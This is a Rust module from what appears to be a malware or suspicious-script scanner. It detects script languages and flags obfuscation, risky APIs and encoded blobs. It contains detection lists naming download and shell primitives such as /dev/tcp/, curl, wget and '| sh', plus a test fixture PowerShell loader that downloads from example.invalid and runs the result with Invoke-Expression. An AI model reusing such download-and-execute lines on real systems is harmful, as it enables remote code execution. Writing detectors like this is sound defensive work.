//! Script language identification and suspicious pattern analysis.
//!
//! Pattern checks only run once a language is established (shebang,
//! extension, or a strong content marker), which keeps ordinary prose that
//! merely mentions `eval(` from being treated as a script.

use std::fmt;
use std::path::Path;

use serde::Serialize;

use crate::indicator::{Indicator, IndicatorKind};

const MAX_INTERPRETER_LENGTH: usize = 128;
const MIN_ENCODED_RUN: usize = 256;

const OBFUSCATION_PATTERNS: &[&str] = &[
    "invoke-expression",
    "iex(",
    "iex ",
    "frombase64string",
    "base64 -d",
    "atob(",
    "eval(",
    "fromcharcode(",
    "-encodedcommand",
    "-enc ",
];

const SUSPICIOUS_API_PATTERNS: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "net.webclient",
    "invoke-webrequest",
    "start-bitstransfer",
    "wscript.shell",
    "createobject(",
    "child_process",
    "os.system",
    "subprocess.",
    "/dev/tcp/",
    "mshta",
    "regsvr32",
    "rundll32",
];

const DOWNLOAD_TOKENS: &[&str] = &[
    "downloadstring",
    "downloadfile",
    "invoke-webrequest",
    "net.webclient",
    "curl ",
    "wget ",
];

const EXECUTION_TOKENS: &[&str] = &[
    "invoke-expression",
    "iex",
    "start-process",
    "| sh",
    "| bash",
    "eval(",
    "exec(",
];

/// Script language inferred from a shebang, extension, or content marker.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum ScriptLanguage {
    Shell,
    PowerShell,
    Python,
    Perl,
    Ruby,
    JavaScript,
    Php,
    Batch,
    VbScript,
    Unknown,
}

impl ScriptLanguage {
    /// Lowercase identifier used in reports.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Shell => "shell",
            Self::PowerShell => "powershell",
            Self::Python => "python",
            Self::Perl => "perl",
            Self::Ruby => "ruby",
            Self::JavaScript => "javascript",
            Self::Php => "php",
            Self::Batch => "batch",
            Self::VbScript => "vbscript",
            Self::Unknown => "unknown",
        }
    }
}

impl fmt::Display for ScriptLanguage {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Shell => f.write_str("Shell"),
            Self::PowerShell => f.write_str("PowerShell"),
            Self::Python => f.write_str("Python"),
            Self::Perl => f.write_str("Perl"),
            Self::Ruby => f.write_str("Ruby"),
            Self::JavaScript => f.write_str("JavaScript"),
            Self::Php => f.write_str("PHP"),
            Self::Batch => f.write_str("Batch"),
            Self::VbScript => f.write_str("VBScript"),
            Self::Unknown => f.write_str("Unknown"),
        }
    }
}

/// How the script language was determined.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "kebab-case")]
pub enum ScriptDetectionSource {
    Shebang,
    Extension,
    Content,
}

impl ScriptDetectionSource {
    /// Lowercase identifier used in reports.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Shebang => "shebang",
            Self::Extension => "extension",
            Self::Content => "content",
        }
    }
}

/// Script facts reported by the analyzer.
#[derive(Debug, Clone, Serialize)]
pub struct ScriptInfo {
    /// Identified language.
    pub language: ScriptLanguage,
    /// Evidence used for the identification.
    pub detected_by: ScriptDetectionSource,
    /// Interpreter from the shebang, when present.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub interpreter: Option<String>,
}

pub(crate) struct ScriptAnalysis {
    pub info: ScriptInfo,
    pub indicators: Vec<Indicator>,
}

pub(crate) fn analyze(header: &[u8], path: Option<&Path>) -> Option<ScriptAnalysis> {
    let text = String::from_utf8_lossy(header);
    let (language, detected_by, interpreter) = detect_language(&text, path)?;
    let lower = text.to_ascii_lowercase();
    let mut indicators = Vec::new();

    if let Some(needle) = first_contained(&lower, OBFUSCATION_PATTERNS) {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptObfuscation,
            format!("script contains '{needle}'"),
        ));
    }
    if let Some(needle) = first_contained(&lower, SUSPICIOUS_API_PATTERNS) {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptSuspiciousApi,
            format!("script references '{needle}'"),
        ));
    }
    if first_contained(&lower, DOWNLOAD_TOKENS).is_some()
        && first_contained(&lower, EXECUTION_TOKENS).is_some()
    {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptDownloadExecute,
            "script combines download and execution primitives",
        ));
    }
    let encoded_run = longest_base64_run(&text);
    if encoded_run >= MIN_ENCODED_RUN {
        indicators.push(Indicator::new(
            IndicatorKind::ScriptEncodedContent,
            format!("script contains a base64-like run of {encoded_run} characters"),
        ));
    }

    Some(ScriptAnalysis {
        info: ScriptInfo {
            language,
            detected_by,
            interpreter,
        },
        indicators,
    })
}

fn detect_language(
    text: &str,
    path: Option<&Path>,
) -> Option<(ScriptLanguage, ScriptDetectionSource, Option<String>)> {
    if let Some((interpreter, language)) = from_shebang(text) {
        return Some((language, ScriptDetectionSource::Shebang, Some(interpreter)));
    }
    if let Some(path) = path {
        if let Some(language) = from_extension(path) {
            return Some((language, ScriptDetectionSource::Extension, None));
        }
    }
    if let Some(language) = from_content(text) {
        return Some((language, ScriptDetectionSource::Content, None));
    }
    None
}

fn from_shebang(text: &str) -> Option<(String, ScriptLanguage)> {
    let first_line = text.lines().next()?;
    let line = first_line.strip_prefix("#!")?.trim();
    if line.is_empty() {
        return None;
    }
    let mut parts = line.split_whitespace();
    let mut interpreter = parts.next()?;
    if Path::new(interpreter)
        .file_name()
        .and_then(|name| name.to_str())
        .is_some_and(|name| name == "env")
    {
        if let Some(next) = parts.next() {
            interpreter = next;
        }
    }
    let language = language_from_interpreter(interpreter)?;
    let interpreter: String = interpreter.chars().take(MAX_INTERPRETER_LENGTH).collect();
    Some((interpreter, language))
}

fn language_from_interpreter(interpreter: &str) -> Option<ScriptLanguage> {
    let name = Path::new(interpreter)
        .file_name()?
        .to_str()?
        .to_ascii_lowercase();
    let base = name
        .split(|character: char| character.is_ascii_digit())
        .next()
        .unwrap_or(&name);
    match base {
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" => Some(ScriptLanguage::Shell),
        "python" => Some(ScriptLanguage::Python),
        "perl" => Some(ScriptLanguage::Perl),
        "ruby" => Some(ScriptLanguage::Ruby),
        "node" | "nodejs" => Some(ScriptLanguage::JavaScript),
        "php" => Some(ScriptLanguage::Php),
        "pwsh" | "powershell" => Some(ScriptLanguage::PowerShell),
        _ => None,
    }
}

fn from_extension(path: &Path) -> Option<ScriptLanguage> {
    let extension = path.extension()?.to_str()?.to_ascii_lowercase();
    match extension.as_str() {
        "sh" | "bash" | "zsh" | "ksh" | "fish" => Some(ScriptLanguage::Shell),
        "ps1" | "psm1" | "psd1" => Some(ScriptLanguage::PowerShell),
        "py" | "pyw" => Some(ScriptLanguage::Python),
        "pl" | "pm" => Some(ScriptLanguage::Perl),
        "rb" => Some(ScriptLanguage::Ruby),
        "js" | "mjs" | "cjs" | "jsx" => Some(ScriptLanguage::JavaScript),
        "php" => Some(ScriptLanguage::Php),
        "bat" | "cmd" => Some(ScriptLanguage::Batch),
        "vbs" | "vbe" => Some(ScriptLanguage::VbScript),
        _ => None,
    }
}

fn from_content(text: &str) -> Option<ScriptLanguage> {
    let trimmed = text
        .trim_start_matches('\u{feff}')
        .trim_start()
        .to_ascii_lowercase();
    if trimmed.starts_with("@echo off") {
        Some(ScriptLanguage::Batch)
    } else if trimmed.starts_with("<?php") {
        Some(ScriptLanguage::Php)
    } else if trimmed.contains("$psversiontable") {
        Some(ScriptLanguage::PowerShell)
    } else if trimmed.contains("wscript.") || trimmed.contains("createobject(") {
        Some(ScriptLanguage::VbScript)
    } else {
        None
    }
}

fn first_contained<'a>(text: &str, needles: &[&'a str]) -> Option<&'a str> {
    needles.iter().copied().find(|needle| text.contains(needle))
}

fn longest_base64_run(text: &str) -> usize {
    let mut longest = 0;
    let mut current = 0;
    for byte in text.bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'=') {
            current += 1;
            longest = longest.max(current);
        } else {
            current = 0;
        }
    }
    longest
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use super::{ScriptDetectionSource, ScriptLanguage, analyze, longest_base64_run};
    use crate::indicator::IndicatorKind;

    #[test]
    fn detects_shebang_interpreter() {
        let analysis = analyze(b"#!/usr/bin/env bash\necho hi\n", None).unwrap();
        assert_eq!(analysis.info.language, ScriptLanguage::Shell);
        assert_eq!(analysis.info.detected_by, ScriptDetectionSource::Shebang);
        assert_eq!(analysis.info.interpreter.as_deref(), Some("bash"));
        assert!(analysis.indicators.is_empty());
    }

    #[test]
    fn detects_extension() {
        let analysis = analyze(b"Write-Host hello", Some(Path::new("test.ps1"))).unwrap();
        assert_eq!(analysis.info.language, ScriptLanguage::PowerShell);
        assert_eq!(analysis.info.detected_by, ScriptDetectionSource::Extension);
    }

    #[test]
    fn detects_content_markers() {
        let analysis = analyze(b"@echo off\necho hello\n", None).unwrap();
        assert_eq!(analysis.info.language, ScriptLanguage::Batch);
        assert_eq!(analysis.info.detected_by, ScriptDetectionSource::Content);
    }

    #[test]
    fn flags_powershell_download_and_execute() {
        let content = br#"$client = New-Object Net.WebClient
$data = $client.DownloadString('http://example.invalid/payload')
Invoke-Expression $data"#;
        let analysis = analyze(content, Some(Path::new("loader.ps1"))).unwrap();
        let kinds: Vec<IndicatorKind> = analysis.indicators.iter().map(|i| i.kind).collect();
        assert!(kinds.contains(&IndicatorKind::ScriptObfuscation));
        assert!(kinds.contains(&IndicatorKind::ScriptSuspiciousApi));
        assert!(kinds.contains(&IndicatorKind::ScriptDownloadExecute));
    }

    #[test]
    fn flags_long_encoded_blob() {
        let content = format!("$payload = '{}'", "QUJD".repeat(80));
        let analysis = analyze(content.as_bytes(), Some(Path::new("loader.ps1"))).unwrap();
        assert!(
            analysis
                .indicators
                .iter()
                .any(|i| i.kind == IndicatorKind::ScriptEncodedContent)
        );
    }

    #[test]
    fn clean_script_has_no_indicators() {
        let analysis = analyze(b"#!/bin/sh\necho hello\n", None).unwrap();
        assert!(analysis.indicators.is_empty());
    }

    #[test]
    fn prose_is_not_a_script() {
        assert!(analyze(b"Remember to call eval() only on trusted input.", None).is_none());
    }

    #[test]
    fn base64_run_length_is_bounded_by_separators() {
        assert_eq!(longest_base64_run("abc def"), 3);
        assert_eq!(longest_base64_run("AA+/=="), 6);
    }
}
